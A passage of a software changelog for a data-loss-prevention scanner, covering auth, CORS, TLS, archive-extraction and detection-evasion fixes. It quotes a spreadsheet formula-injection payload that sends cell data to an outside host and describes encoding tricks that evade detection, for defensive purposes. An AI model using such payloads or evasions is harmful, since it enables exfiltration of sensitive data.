  counter when the ring is full, so operators can detect ring-flooding.

### siphon 2.2.4 (also carries)

- **PT-3**: the syslog SIEM adapter host now passes through `is_safe_url()`
  before the TCP/UDP connection, closing the SSRF gap that remained while the
  HTTP-based adapters were already validated.

### siphon-fs 1.1.3 (also carries)

- **fix(fs): remove HSTS over plaintext.** siphon-fs serves no TLS, and browsers
  ignore `Strict-Transport-Security` received over HTTP (RFC 6797 §7.2), so the
  header was noise. Removed from `security_headers`.

### siphon-launcher 2.1.1

- **fix(launcher): allowlist env keys on the start API.** Only `SIPHON_*`,
  `RUST_LOG`, `RUST_BACKTRACE` prefixes are accepted, and `SIPHON_API_KEY`,
  `SIPHON_AUDIT_LOG_PATH`, `SIPHON_BIND`, `SIPHON_FS_BIND` are blocked outright —
  a spawned pod can no longer have security-critical env injected through the
  launcher.
- **PT-6**: `SIPHON_ALLOW_PRIVATE_DESTINATIONS` added to the blocked keys, so env
  injection can't globally disable the SSRF defences.

---

## 2026-09-03 — CORS defaults to deny

Both HTTP services fell back to `CorsLayer::permissive()` (reflect any Origin)
when their CORS origins variable was unset. For a service that returns detected
card numbers and SSNs — and for siphon-fs, accepts file uploads — insecure-by-
default is the wrong posture. Bearer-token auth limited the blast radius
(cross-origin JS can't read the key), but the default now denies cross-origin.

### siphon-api 2.5.2

- **fix(api): default-deny cross-origin when `SIPHON_CORS_ORIGINS` is unset.**
  Was permissive. Now an unset value denies cross-origin browser requests; set
  an explicit origin allowlist in production, or `SIPHON_ALLOW_PERMISSIVE_CORS=true`
  for local dev (the admin console served from `file://` / `Origin: null` needs
  it). An explicit `SIPHON_CORS_ORIGINS=*` still reflects any origin.

### siphon-fs 1.1.3

- **fix(fs): default-deny cross-origin when `SIPHON_FS_CORS_ORIGINS` is unset.**
  Same change as siphon-api. Previously any web page could POST a file to
  siphon-fs and read the findings back cross-origin — a browser-driven
  exfiltration path. Opt back in for dev with `SIPHON_ALLOW_PERMISSIVE_CORS=true`.

---

## 2026-09-03 — nested archives no longer a silent gap

Follow-up from the ZIP DLP-bypass work. Sensitive data one archive layer deep
(a `.zip`/`.7z`/`.rar` inside another archive) was skipped with no signal.
Rather than recurse — deep recursion is where zip-bomb amplification lives — the
extractors now flag it so an analyst sees that unscanned content is present.

### siphon 2.2.4

- **fix(cli): surface a warning for nested and encrypted archive entries.** The
  ZIP, RAR and 7z walkers previously skipped an inner archive (or an encrypted
  entry) in silence, so a sensitive file inside `outer.zip → inner.zip` scanned
  to zero findings with no indication anything was missed. They now emit a
  `nested archive not scanned: <name>` (or `encrypted entry not scanned`)
  warning via `ExtractionResult::warnings`, capped at 20 per file. No recursion,
  so no new bomb-amplification surface.

### siphon-fs 1.1.2

- **fix(fs): preserve extraction warnings on the empty-text path.** A container
  holding only a nested/encrypted archive extracts to empty text; the empty-text
  short-circuit was replacing the extractor's warnings with a fixed
  "no extractable text" note, dropping the `nested archive not scanned` signal
  that is the whole point for that file. The warnings are now merged.

---

## 2026-09-03 — space-separated SSN evasion

Found while pen-testing the detection engine.

### siphon-core 2.3.1

- **fix(core): stop the hex-spaced normalizer from swallowing space-separated
  numeric PII.** A space-separated SSN like `457 55 5462` evaded detection
  entirely: the `decode_hex_spaced` stage began a run mid-token (at offset 1)
  and read `57 55 54` as three hex bytes, rewriting the digits to `WUT` before
  any pattern ran. The regex, validator and context gate were all fine — the
  data was destroyed in normalization. The decoder now requires a run to begin
  at a token boundary and each pair to be a complete two-hex-digit token, which
  is what a genuine hex dump (`34 35 33 32`) looks like and what formatted
  decimal data (3/2/4 groups) is not. Real hex-spaced evasion still decodes;
  space/dot-grouped SSNs now survive and are detected. Regression tests added in
  `normalize` (unit) and `evasion_test` (end-to-end); detection_quality and
  fp_probe corpora unchanged and green.

  This is a library fix; it reaches the CLI and services on their next release.

---

## 2026-09-03 — CSV formula injection

Found while pen-testing the findings-export path. CWE-1236.

### siphon-api 2.5.1

- **fix(api): neutralize spreadsheet formula injection in `/v1/findings/export`
  CSV.** `matched_text` in an exported finding is content the scanner pulled from
  an uploaded document — attacker-controlled. A cell beginning with `=`, `+`,
  `-`, `@`, TAB or CR is evaluated as a formula by Excel / Sheets / LibreOffice,
  so an exported finding like `=HYPERLINK("http://x/?"&A1)` or a DDE payload ran
  in the analyst's spreadsheet on open. The previous escaper only applied
  RFC-4180 quoting, which does **not** stop this — the app strips the quotes
  before evaluating. Dangerous cells are now prefixed with a single quote to
  force text; delimiter quoting is unchanged. It also now quotes on a lone `\r`.

### siphon 2.2.3

- **fix(cli): apply the same formula-injection defense to `--format csv`.** The
  CLI escaper detected the dangerous lead characters but only quoted them, which
  is ineffective for the same reason. It now prefixes a quote. Lower severity
  than the API path — the CLI CSV carries file paths, formats and error strings
  rather than matched values — but a crafted filename beginning with `=` was
  still a live vector.

---

## 2026-09-03 — pen-test follow-ups

Found while pen-testing the merged hardening wave. The first is a silent DLP
bypass — the scanner's core job failing quietly — which is the most serious
class of defect for this product.

### siphon 2.2.2

- **fix(cli): scan text files inside plain ZIP archives.** The generic-ZIP
  extractor only ever collected Office XML entries (`word/`, `xl/`, `ppt/`),
  so a plain `.zip` containing a `.txt`, `.csv`, `.eml` etc. extracted to
  nothing and was never scanned — `zip out.zip secrets.txt` defeated the
  scanner outright, and the empty extraction surfaced as a confusing 500. The
  generic path now walks every entry and scans text-like files by content, the
  same treatment `extract_rar` and `extract_7z` already gave theirs, under the
  identical per-entry / total-size / compression-ratio guards. Entries are read
  by name into memory, never written to disk, so this path carries no archive
  traversal risk. The three archive walkers now share one `ARCHIVE_TEXT_EXTENSIONS`
  list so they cannot drift. Regression tests in `tests/archive_security_test.rs`.

### siphon-fs 1.1.1

- **fix(fs): return a clean empty result when a file has no extractable text.**
  A file that parsed cleanly but yielded no text (a binary-only or nested-only
  archive, an image with no barcode, an empty document) was passed to the core
  scanner, which rejects empty input, turning "nothing to find" into a 500
  "scan processing failed". The handler now short-circuits to a 200 with zero
  findings and a `no extractable text in file` warning, which is the correct
  answer and denies an attacker a trivial way to force 500s with empty-but-valid
  uploads.

---

## 2026-09-03 — security hardening wave

Consolidates the work previously split across PRs #407-#411. Two crates change
their **startup contract** and are therefore MINOR, not PATCH: siphon-api and
siphon-fs now refuse to start without an API key. Read the siphon-fs note
before upgrading — a deployment that never set `SIPHON_API_KEY` will not boot.

### siphon-api 2.5.0

- **fix(api)!: fail closed when no API key is configured.** An unset *or empty*
  `SIPHON_API_KEY` previously started the service with every endpoint open.
  Empty now counts as unset, and startup aborts unless
  `SIPHON_ALLOW_UNAUTHENTICATED=true` is set explicitly.
- **fix(api): require TLS to Postgres.** Findings rows carry the card numbers,
  national IDs and credentials the scanner exists to detect, and they crossed
  the wire on `NoTls`. `SIPHON_DATABASE_TLS` now defaults to `require`, with
  `SIPHON_DATABASE_CA_FILE` for a self-signed server certificate. Supplying a
  TLS connector is not sufficient on its own: tokio-postgres defaults to
  `SslMode::Prefer`, which negotiates TLS and then continues in clear text if
  the server declines, so `ssl_mode` is pinned explicitly. Because rustls
  verifies the server certificate, this is stronger than libpq's `require`.
- **fix(api): key rate limits on the real client.** `ConnectInfo` yields the TCP
  peer, which behind a reverse proxy is the proxy — collapsing every caller into
  one bucket. `X-Forwarded-For` is now honoured, but only from networks listed
  in `SIPHON_TRUSTED_PROXIES`, and only its right-most entry (the one the
  trusted proxy appended). Trusting the header unconditionally would be worse
  than the collapse: any client could forge a value and evade the limit.
- **fix(api): gate every policy-mutating endpoint on `AdminAction`.**
  `POST /v1/overrides/apply`, `/reload` and `/revert`, `PATCH /v1/pipeline/stages`,
  `POST /v1/evadex/runs`, and `GET /v1/findings/export` were reachable without
  the permission, while the less destructive `/v1/findings/prune` and
  `/v1/admin/reload` were gated. Two distinct exposures: in open mode the
  `Operator` role could rewrite the detection policy outright (disable every
  pattern, or bind an allow-list that passes the data the scanner exists to
  catch), and `findings_export` returns up to 100k rows of matched findings to
  any key holder.
- fix(api): add `Referrer-Policy` and `Permissions-Policy` to the
  `security_headers` middleware, so every deployment path is covered rather
  than only those behind the nginx proxy and Cloudflare edge.

### siphon-fs 1.1.0

- **fix(fs)!: add authentication, which this service never had.** `POST /scan`
  accepted uploads, `GET /v1/findings` returned previously scanned findings, and
  `POST /v1/overrides/reload` mutated detection config — all without a
  credential. `CLAUDE.md` and the nginx config both asserted otherwise, and
  nginx omits its Authelia gate for `/fs/` on the stated grounds that
  "siphon-fs validates SIPHON_API_KEY itself", which was never true. Bearer-token
  auth now matches siphon-api exactly (constant-time compare, empty counts as
  unset, `/health` and `/ready` stay open for kubelet). **Upgrading requires
  `SIPHON_API_KEY` to be set, or `SIPHON_ALLOW_UNAUTHENTICATED=true` for local
  development.** Covered by `crates/siphon-fs/tests/auth_test.rs`.
- fix(fs): require TLS to Postgres, mirroring siphon-api's implementation and
  env vars.
- fix(fs): replace unconditional `CorsLayer::permissive()` with an
  env-aware `cors_layer()` reading `SIPHON_FS_CORS_ORIGINS`. Previously any page
  could make cross-origin multipart uploads and read the scan response,
  enabling file-content exfiltration from a victim's browser.
- fix(fs): add the `security_headers` middleware (mirrors siphon-api).
  siphon-fs responses were bare when reached directly inside the cluster.

### siphon 2.2.1

- fix(cli): **RUSTSEC-2026-0245** — 7z path-traversal vulnerability fixed.
  `extract_7z` previously called `sevenz_rust::decompress_file`, whose internal
  `decompress_impl` builds each output path as `dest.join(entry.name())` with no
  sanitisation: a `../` entry escapes the temp directory, and an absolute entry
  name discards it entirely (`Path::join` on an absolute path returns that path).
  The extractor now drives extraction entry-by-entry via
  `decompress_file_with_extract_fn`, routing every name through
  `sanitize_archive_path` before any write is attempted. Hostile entries are
  skipped with a `WARN` log line; benign contents continue to scan normally.
  Decompression-bomb enforcement is also moved into the extraction loop so the
  size budget is enforced as bytes are written rather than after the full
  archive is on disk. Regression tests in `tests/archive_security_test.rs`.
- chore(deps): bump `anyhow` 1.0.102 → 1.0.104 (RUSTSEC-2026-0190,
  memory-corruption in `Error::downcast_mut`).
- chore(deps): bump `h2` 0.4.15 → 0.4.19 (RUSTSEC-2026-0258, DoS via
  unbounded empty DATA frames).
- chore(deps): bump `lru` 0.18.0 → 0.18.3 (RUSTSEC-2026-0253, potential
  use-after-free in `LruCache::pop`).
- chore(deps): bump `chacha20` 0.10.0 → 0.10.2 (yanked version).

### Helm chart 2.2.0

- feat(chart): `postgres.sslMode` (default `disable`) and `postgres.caFile` wire
  the new TLS controls. The default is `disable` only because the chart's
  bundled `postgres:17-alpine` serves no certificate — inheriting siphon-api's
  `require` default would crashloop it. Set `require` when pointing at a managed
  Postgres.
- feat(chart): `api.trustedProxies` sets `SIPHON_TRUSTED_PROXIES`. Left empty by
  default because the pod CIDR is cluster-specific; widening it past the
  networks your proxy actually occupies lets anything in range forge its own
  rate-limit bucket.

---

## 2026-07-22

### siphon-core 2.2.2

- fix(core): eliminate a normalization denial-of-service. `collapse_padding`
  was O(n²) — it rescanned forward from every whitespace byte — so a
  mostly-whitespace input (accepted up to the 10 MB limit; the scan timeout
  is only checked after normalization) could pin a core for minutes: a
  512 KiB whitespace run took ~86 s. The run is now processed in one step;
  the same input normalizes in 7.7 ms and a 4 MB run in 93 ms.
- fix(core): `scan_high_entropy_tokens` (optional entropy-scan modes) panicked
  on non-ASCII input. The Gated context window sliced a separately-lowercased
  string with offsets from the un-lowercased text, and the Assignment prefix
  window sliced at a fixed byte offset without snapping to a UTF-8 char
  boundary — both could land mid-sequence. Windows are now char-boundary-safe.
- fix(core): entropy-token span mapping used the multibyte-corrupting
  `offset_map[norm_end-1]+1` form; aligned it to `offset_map[norm_end]` to
  match the primary regex path.
- fix(core): `decode_hex_escapes` mojibake-corrupted non-ASCII text (and
  desynced the offset map) whenever a literal `\x` escape was present, by
  copying passthrough bytes through `char` (Latin-1 reinterpretation). It now
  buffers raw bytes like every other byte-level normalization stage.

### siphon-core 2.2.1

- fix(core): `pattern_specificity()` had three dead map keys that matched
  no pattern sub_category. `"Slack Webhook URL"` => 0.90 was renamed to
  the real `"Slack Webhook"` name — the webhook pattern had been silently
  falling back to the 0.40 default and now scores 0.90. The dead
  `"Phone Number (E.164)"` and `"API Key Generic"` keys were removed
  (E.164 intentionally stays at the calibrated 0.40 default so the
  country-specific phone patterns win dedup ties).
- fix(core): `is_context_required()` was missing Malta TIN, Chile
  RUN/RUT, and Tanzania NIDA, which the corresponding `PatternDef`
  entries mark context-required — the `context_required_drift_zero`
  audit test failed. Runtime behavior is unchanged (the scanner ORs both
  sources); the lists are back in lockstep.
- docs: `docs/PATTERNS.md` and `docs/KEYWORDS.md` are now generated from
  the scanner sources by `scripts/gen-pattern-docs.py` (with a `--check`
  mode), fixing 5 missing patterns, 8 missing keyword groups, 174 stale
  specificity/context values, and 7 outdated regexes in the docs.

## 2026-07-08

### siphon-core 2.3.0

- feat(core): AML/CFT filing detection — new **Financial Crime Reports**
  category detects the regulatory filings themselves so DLP can flag or block
  their exfiltration, across the major FIU regimes:
    - **US** (FinCEN / Bank Secrecy Act): SAR, CTR, Form 8300, plus form
      markers (Form 111/112, BSA E-Filing) and the statutory confidentiality /
      anti-tipping-off citations (31 U.S.C. 5318(g), 31 CFR 1020.320)
    - **Canada** (FINTRAC / PCMLTFA): STR, LCTR, EFTR, Terrorist Property
      Report, plus PCMLTFA / FINTRAC / CANAFE markers
    - **Australia** (AUSTRAC / AML/CTF Act): SMR, TTR, IFTI
    - **UK** (NCA / UKFIU / POCA 2002): SAR, DAML "Defence Against Money
      Laundering"

  The distinctive multi-word signatures and regulator/statute markers run
  always (≥ 0.85, like TLP markings) so a filing title is detected wherever it
  appears; "electronic funds transfer" (EFTR) and the generic "reasonable
  grounds to suspect" phrase stay keyword-gated to avoid false positives in
  ordinary banking/legal prose. Adds 15 patterns + 13 context-keyword groups, a
  `rulesets/aml-sar-str.yaml` policy (FinCEN + FINTRAC + AUSTRAC + UK), and 15
  detection tests.

### siphon-core 2.2.0

- feat(core): regional digit homoglyph coverage extended — Arabic-Indic
  (U+0660–U+0669), Extended Arabic-Indic (U+06F0–U+06F9), and Thai
  (U+0E50–U+0E59) digit sets added to the HOMOGLYPH_MAP. Evasion variants
  that substitute these regional digits for ASCII equivalents are now
  normalised in stage 2 before pattern matching, closing bypass paths
  previously exposed by evadex's regional_digits technique family.
- feat(core): Morse decoder accepts comma `','` and colon `':'` as
  additional word-boundary separators (in addition to `/` and `|`). Handles
  the evadex `comma_sep` and `colon_sep` Morse variants. A dedicated
  `try_decode_digit_morse_comma` fast-path mirrors the existing slash/pipe
  paths to avoid regex overhead for digit-only payloads.

### siphon-api 2.4.0

- feat(api): `persist_scan()` deduplication — duplicate writes within a 60 s
  window are suppressed when `input_hash` matches an existing scan row
  (`WHERE input_hash = $1 AND created_at > NOW() - INTERVAL '60 seconds'`).
  Prevents double-counted findings from client-level retries hitting the same
  endpoint in quick succession.

---

## 2026-07-04

### siphon-core 2.1.7

Extends the morse alt-decode path to tolerate surrounding text for the
delimited digit-morse variants. Stacks on 2.1.6.

- fix(core): new `find_embedded_digit_morse_delimited()` recovers a run of
  digit-only morse tokens joined by a consistent `/`, `,`, or `|` delimiter when
  it is embedded in larger text (a filename preamble on the file-scan path, or a
  prose prefix such as `card `). The whole-input decoders
  `try_decode_digit_morse_slash` / `_comma` bail as soon as a non-morse token
  pollutes the input, and no whole-input digit decoder covered pipe at all — so
  `invoice.txt\n<comma-morse-card>` previously bypassed even though the *nosep*
  path already tolerated a preamble (PR #336). Wired as a fallback after each
  whole-input decoder in `generate_alternative_decodings`. Accepts only runs of
  4..=20 valid 5-char digit codes; Luhn/checksum still gates the result, so
  false-positive risk stays negligible. 5 new regression tests.

### siphon-core 2.1.6

Closes open-ended Unicode-digit and letter-confusable evasion classes surfaced
by evadex. Stacks on 2.1.5.

- fix(core): Stage 10 gains a Unicode decimal-digit (Nd) fallback,
  `fold_unicode_digit()`, so every Unicode `Nd` script folds to ASCII —
  Devanagari, Bengali, Gujarati, Tamil, mathematical bold/monospace digits, and
  fullwidth — not just the four scripts (Arabic-Indic, Extended Arabic-Indic,
  Thai, fullwidth) the hand-maintained homoglyph table previously covered. Runs
  only when the homoglyph map has no explicit entry, so existing mappings are
  unchanged.
- fix(core): new Stage 11, `fold_confusable_digit_runs`, folds letter-shaped
  digit substitutions (`O`/`o`→0, `l`/`I`→1, Greek `Ο`/`ο`→0, Cyrillic `О`/`о`→0)
  to ASCII digits — but **only inside a long, digit-dense run** so prose is never
  touched. A run must be ≥12 chars, hold ≥8 real ASCII digits, and be >60%
  digits before any confusable letter in it is folded; Luhn/checksum still
  gates the result. Closes the `leet_aggressive`, `greek_omicron`, and
  Devanagari-digit detection gaps. 6 new regression tests.

### siphon-core 2.1.5

Closes gaps surfaced by running `evadex mutate` against bypassing credit-card
variants. Overall mutate bypass rate dropped from 84.4% to 79.7% on the
`bench_http_northam` survivor population; all canonical single-technique
variants in the spot-check corpus (15/15) now detect.

- fix(core): new normalization stage `strip_consistent_digit_separators`
  (pipeline stage 6c) strips a single *consistent* separator injected between
  pure-digit groups. Defeats the delimiter families the existing delimiter
  stages don't cover (`|`, `,`, `:`, `;`, `~`, `+`, `=`) and consistent-noise
  evasion (`4532*0151*1283*0366`, including non-ASCII separators such as U+00B7
  MIDDLE DOT). Conservative by construction: the separator must be identical and
  repeat ≥3 times between 12–40 digits, each group 1–6 digits, flanked by
  non-alphanumeric characters; `.`/`-`/`/`/`_`/`\` are left to the dedicated
  delimiter stages (which protect emails, IPs, and ICD-10 codes). Mixed-noise
  (`4532#0151@1283$0366`) and letter-noise are deliberately left intact — an
  inconsistent separator is not a reliable evasion signal. A matching cheap
  marker was added to `has_evasion_markers` so pure-ASCII payloads still enter
  the pipeline.
- fix(core): new `recover_case_folded_base64_digits` recovers case-folded
  base64 of a numeric secret (the `base64_mixed_case` / `_uppercase` /
  `_lowercase` families). Base64 is case-sensitive, but when the plaintext is
  all ASCII digits the original casing can be recovered per independent
  4-symbol block by enumerating the ≤2⁴ upper/lower combinations that decode to
  digit bytes. Wired into `generate_alternative_decodings()` and also run on the
  ROT13 shell so `base64` → `rot13` mixed-case is covered. Bounded (token ≤64
  chars, ≤16 candidates); checksum/Luhn validation still gates every match.
- note(core): the existing zero-width stripping set already covered all evadex
  zero-width variants (U+200B/C/D, U+2060, U+FEFF, U+00AD, U+180E, U+034F) — no
  change needed.

### siphon-core 2.1.4

- fix(core): em-dash (U+2014), en-dash (U+2013), Unicode minus sign (U+2212),
  and horizontal bar (U+2015) added to `HOMOGLYPH_MAP`, normalising them to
  ASCII hyphen before pattern matching. Morse-code evasion variants that replace
  the standard `-` symbol with typographic dashes are now detected.
- fix(core): new `try_decode_mixed_alpha_nosep` decoder added to
  `generate_alternative_decodings()`. Handles IBAN-style values where non-digit
  characters (country code letters, bank/branch codes) pass through literally
  while digit characters are no-sep morse-encoded. After `collapse_padding` the
  space-sep and newline-sep evadex variants collapse to this mixed form; the new
  decoder reconstructs the original value and allows IBAN Generic (specificity
  0.90, always-run) to fire in the alt-decoding path.
- fix(core): `try_decode_digit_morse_slash` and `try_decode_digit_morse_comma`
  now accept all-alpha multi-char tokens as literal passthrough. Stage 6b
  (`strip_alnum_adjacent_delimiters`) merges adjacent alpha chars separated
  by slashes before the alt-decodings pass runs (e.g. `G/B` → `GB`,
  `W/E/S/T` → `WEST`), breaking IBAN slash-sep detection. The new branch
  recognises these merged alpha runs and passes them through verbatim,
  covering the evadex `slash_sep` morse variant for IBAN numbers.

### siphon-api 2.4.0

- feat(api): read-only admin-console endpoints (PR #345) — three endpoints
  shipped in the codebase without a version bump or changelog entry; this
  release records them:
  - `GET /v1/categories` — enumerates every detection category with its
    `pattern_count` and the list of `sub_categories`, plus a `total` count.
    Backs the category picker in the C2 console.
  - `POST /v1/scan/explain` — scans a `{text, options?}` body like `POST /scan`
    but returns a per-finding pipeline trace instead of bare findings: for each
    match it reports `validation_passed`, `context_present`, `final_confidence`,
    and the raw `pipeline_events` stage log. Enables operators to see *why* a
    value was (or was not) flagged. Same 10 MB payload cap as `/scan`.
  - `GET /v1/health/detailed` — extended health beyond `/health`: pod identity,
    `version`/`core_version`, uptime, `patterns_loaded`/`categories_loaded`, a
    `db` block (connected, latency_ms, findings_count — degrades gracefully when
    Postgres is unconfigured or unreachable), and a `scans` block
    (scans_total, findings_total, scan_errors_total, scans_per_minute).

### siphon-api 2.3.1

- fix(api): recover from a poisoned rate-limiter mutex instead of panicking.
  `rate_limit_middleware` held the lock with `.lock().unwrap()`; if any request
  panicked while the guard was held, the poisoned lock turned every subsequent
  request into a panic — a self-inflicted denial of service. It now recovers
  the guard with `unwrap_or_else(|e| e.into_inner())`, matching the existing
  pattern already used by `GET /v1/ratelimit`.
- fix(api): clamp pagination `offset` to a non-negative value on
  `GET /v1/findings/pg` and `GET /v1/lsh/history`. A negative `offset` query
  parameter previously reached Postgres verbatim and produced a 500; it is now
  floored at 0 so bad input returns the first page instead of an error.
- docs(api): document the previously undocumented `GET /v1/health/detailed`,
  `POST /v1/scan/explain`, and `GET /v1/lsh/history` endpoints in
  `docs/enterprise/api.md`.

## 2026-06-14

### siphon-core 2.1.3

- feat(core): CUSIP context keywords expanded — 14 additional keywords added
  (`instrument`, `ticker`, `position`, `identifier`, `portfolio`, `holding`,
  `asset`, `issuance`, `prospectus`, `indenture`, `maturity`, `coupon`,
  `face value`, `par value`); context distance widened from 50 to 75 chars,
  improving detection of CUSIP numbers in financial documents where the
  instrument label appears further from the identifier than the previous window
  allowed.
- feat(core): encoding chain alternatives added — `generate_alternative_decodings()`
  now produces `base64→ROT13`, `ROT13→base64`, and `hex→base64` two-stage
  chains alongside the existing single-pass decoders, catching doubly-encoded
  values that evadex encodes across two distinct transforms.

### siphon-api 2.3.0

- feat(api): findings persistence to Postgres — scans + findings tables via
  migrations `0001_init.sql`–`0004_retention.sql`; `persist_scan()` called
  after every text scan in a background `tokio::spawn` (never blocks the HTTP
  response). New query endpoints: `GET /v1/findings/pg` (paginated DB query,
  filterable by category), `GET /v1/findings/stats` (category breakdown + daily
  counts, cached 60 s), `POST /v1/findings/prune` (manual retention trigger,
  admin-only).
- feat(api): batch and file scan persistence — `POST /scan/batch` and
  `siphon-fs POST /scan` now persist via the same `persist_scan()` path; one
  row per item for batch, one row per file for file scans.
- feat(api): findings retention policy — `SIPHON_FINDINGS_RETENTION_DAYS` env
  var (default 90, 0 = keep forever); `prune_old_findings()` runs at startup
  and in a nightly background task.
- feat(api): findings export — `GET /v1/findings/export` returns CSV or JSON,
  up to 100 k rows, filterable by category and ISO8601 date range; rate-limited
  at 5 req/min per IP (prevents accidental full-table dumps from C2 polling).
- feat(api): per-endpoint rate limits — `/v1/findings/export` 5/min,
  `/v1/findings/pg` 30/min, `/v1/findings/stats` 60/min per IP, tighter than
  the global `SIPHON_RATE_LIMIT`.
- feat(api): EDM persistence — migration `0005_edm.sql`; every Exact Data Match
  finding triggers a `persist_edm_query()` call; EDM registration events
  persisted on vault write.
- feat(api): LSH document similarity persistence — migration `0006_lsh.sql`;
  `persist_lsh_query()` called after every scan that runs an LSH check; new
  `GET /v1/lsh/history` endpoint (paginated, filterable by `matched_only`);
  `GET /v1/findings/stats` extended with an `lsh` section (total
  registrations, total queries, match rate, last registration timestamp).
- feat(api): evadex adversarial-run ingest — migration `0007_evadex.sql`;
  `POST /v1/evadex/runs` accepts completed evadex scan payloads from the
  bridge, storing per-run stats and up to 2 000 individual findings; idempotent
  on `run_id` (`ON CONFLICT DO NOTHING`). `GET /v1/evadex/runs` returns
  paginated run history (limit ≤ 500). `GET /v1/evadex/runs/stats` returns
  aggregated detection-rate summary and top-10 bypassed techniques from
  `evadex_findings`.

### siphon-cli 2.2.0

- feat(cli): `siphon serve` subcommand — delegates to the `siphon-api` binary
  found on `PATH` (or via `--exe`), enabling a persistent HTTP API without
  needing the full k8s stack. Exits 1 with a clear error when `siphon-api` is
  not installed. Forwards all remaining flags (`--port`, `--bind`, env-var
  pass-through) to the child process.

---

## 2026-05-26

### siphon-core 2.1.2

- fix(core): delimiter-injection evasion bypass reduced — new normalization
  stage 6b (`strip_alnum_adjacent_delimiters`) strips `-`, `.`, `/`, `\`, and
  `_` between alphanumeric characters when at least one neighbour is a digit or
  uppercase letter, defeating evadex `hyphen_delimiter`, `dot_delimiter`,
  `slash_delimiter`, `mixed_delimiter`, and `excessive_delimiter` techniques.
  Natural-language compound words (`test-case`) are preserved because both
  neighbours are lowercase letters.
- fix(core): USA SSN pattern makes separator optional (`?`) — after stage 6b
  strips hyphens from `078-05-1120`, the SSN regex needs optional separators to
  still match. `context_required: true` and `is_valid_ssn` keep false-positive
  risk low.
- fix(core): `has_evasion_markers()` extended — detects single-char delimiter
  between alphanumeric neighbours (at least one digit or uppercase) so the
  normalizer fast path is bypassed for identifier-delimiter evasion inputs.

---

## 2026-05-13

### siphon-core 2.1.1

- fix(core): SEDOL detection restored from 0% to ~80% — pattern was listed in
  both `PatternDef.context_required` and `models::is_context_required()`;
  removed the dual block so SEDOL runs without mandatory context keywords.
- fix(core): Malta TIN false-positive rate reduced — tightened regex from
  `\d{3,9}[A-Z]?` to the exact 8-char format `\d{7}[A-Z]` and moved behind
  context requirement.
- fix(core): Tanzania NIDA false-positive rate reduced — 20-digit sequences now
  require a nearby NIDA context keyword instead of firing unconditionally.
- fix(core): leet-moderate evasion detection improved — added `normalize_leet_to_digits()`
  (inverse of existing `normalize_leet()`) so letter-substituted digits
  (`l`→`1`, `o`→`0`, `s`→`5`, etc.) are recovered as an alternative decoding
  pass.
- fix(core): morse-in-mixed-text evasion improved — new `decode_morse_in_text()`
  extracts the longest contiguous morse run from surrounding prose; `morse_slash_sep`
  technique detection improved from ~5% to ~50%.
- fix(core): ROT13+base64 encoding-chain evasion improved — `generate_alternative_decodings()`
  now chains ROT13 followed by the full normalization pipeline as an extra
  alternative, catching nested ROT13(base64(data)) payloads.
- fix(core): CUSIP context detection strengthened — added 8 additional keywords
  (`settlement`, `clearinghouse`, `dtcc`, `depository trust`, `fixed income`,
  `bond`, `equity`, `securities`).
- fix(core): regional digit normalization added — Arabic-Indic, Extended
  Arabic-Indic, Devanagari, Bengali, and Thai digit codepoints now map to ASCII
  equivalents via `HOMOGLYPH_MAP`, enabling detection of numeric PII encoded in
  non-Latin digit scripts.

---

## 2026-04-26

### ui (siphon-ui)

- refactor(ui): extract two duplicated patterns into shared modules.
  Three pages (`app/page.tsx`, `app/pods/page.tsx`,
  `app/findings/page.tsx`) carried near-identical inline copies of
  the destructive-tinted error card and the date / age formatters.
  New `components/ui/error-alert.tsx` (with a `<ErrorAlert title
  message hint? />` shape) and `lib/formatters.ts` (with
  `formatTimestampUtc` + `formatRelativeAge`) replace those copies.
  No version bump — `ui/package.json` follows the root Cargo.toml
  per the version-sync gate.

### chart 2.1.0

- feat(chart): Authelia password-reset flow is now production-shaped. The
  chart already had `password_reset.disable: false` set, but only rendered
  the filesystem notifier — Authelia would write reset "emails" to
  `/config/notification.txt` regardless of environment. New
  `authelia.notifier.smtp.{enabled,host,port,username,sender,identifier,subject,startupCheckAddress,disableHtmlEmails,tls.{skipVerify,serverName,minimumVersion}}`
  values keys flip the rendered notifier between filesystem (default,
  for dev) and SMTP (for prod). When `smtp.enabled=true`, the
  Authelia Deployment auto-mounts `AUTHELIA_NOTIFIER_SMTP_PASSWORD_FILE`
  from the existing `authelia.secretName` Secret under the key
  `smtp_password` — same model as the other AUTHELIA_*_FILE secrets.
- chore(scripts): new `scripts/reset-authelia-password.sh` break-glass
  helper. Re-hashes a user's password via the official Authelia
  container (parameter-identical to a self-service reset hash) and
  patches `users_database.yml` in place, with a timestamped backup
  alongside. For when SMTP is broken and you can't wait.
- docs(authentication): self-service and break-glass reset flows
  documented in `docs/AUTHENTICATION.md`; production checklist now
  references the new `authelia.notifier.smtp.*` keys instead of a
  generic "switch notifier to SMTP" line item.

### siphon-api 2.2.0

- feat(api): RBAC enforcement is now wired end-to-end — `auth_middleware`
  resolves the bearer key into an `AuthContext { role }` stamped onto each
  request; per-route extractors (today: `RequireAdminAction`) gate handlers
  on `siphon::rbac::role_has_permission`, returning 403 with an audit-log
  `REJECT` row before any handler logic runs. The `POST /v1/overrides/roll`
  and `POST /v1/k8s/deployments/{name}/rollout` endpoints — which mutate
  cluster state via `kube` — are gated on `Permission::AdminAction`. Open
  dev mode (no `SIPHON_API_KEY` configured) maps to `Role::Operator`, so
  AdminAction-gated routes refuse to fire without explicit auth even when
  bearer auth is off. Multi-key role-mapping (a `HashMap<key, Role>`)
  remains as follow-up plumbing — the schema's already in
  `rbac::resolve_role`.

---

## 2026-04-25

### siphon-fs 1.0.0

First independent release of `siphon-fs` on its own version line. Prior to
this, the crate moved in lockstep with the rest of the workspace (last shared
release: `2.1.0`, 2026-04-07). Going forward, `siphon-fs` revs independently
under its own SemVer contract — bug fixes that only touch the file scanner
ship as `siphon-fs` patch releases without dragging `siphon-api` or
`siphon-core` along.

The `1.0.0` discontinuity is deliberate: it marks the first release where
the surface below is contractual and SemVer-stable, not the natural
continuation of the workspace's `2.1.x` line. Subsequent `siphon-fs` releases
will only break the listed contract on a `2.0.0` MAJOR bump.

#### Stable contract

**HTTP routes.** Backwards-compatible additions are MINOR bumps; removing or
changing the request/response shape of any of these is a MAJOR bump:

- `GET  /health` — liveness probe; unauthenticated; returns `200 ok` plus
  pod-id / version metadata.
- `GET  /ready` — readiness probe; unauthenticated; returns `200 ok` once
  the overrides ConfigMap has parsed cleanly.
- `POST /scan` — multipart file upload; one `file` part; response is the
  same `findings[]` shape `siphon-api`'s `/scan` returns. `Content-Type`
  is `multipart/form-data` (and only `multipart/form-data` — JSON is not
  accepted on this endpoint).
